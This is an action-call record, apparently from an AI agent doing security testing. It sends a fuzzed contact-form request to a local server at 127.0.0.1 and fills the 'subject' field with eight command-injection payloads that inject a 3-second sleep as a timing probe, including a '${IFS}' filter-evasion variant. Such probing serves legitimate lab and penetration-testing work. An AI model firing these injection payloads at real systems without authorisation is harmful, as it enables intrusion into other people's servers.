# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"delay-seconds":0.3,"form":{"email":"alice@example.com","fullname":"Alice","message":"cmdtest","phone":"1234567890","subject":"{{params(s)}}","submit":""},"fuzztag":true,"max-body-size":120,"max-requests":8,"timeout":15,"url":"http://127.0.0.1:32979/send.php","variables":{"s":["Hello","Hello;sleep 3","Hello$(sleep 3)","Hello`sleep 3`","Hello|sleep 3","Hello\u0026\u0026sleep 3","Hello\nsleep 3","Hello;sleep${IFS}3"]}},"identifier":"cmd_injection_subject_timing"}
```

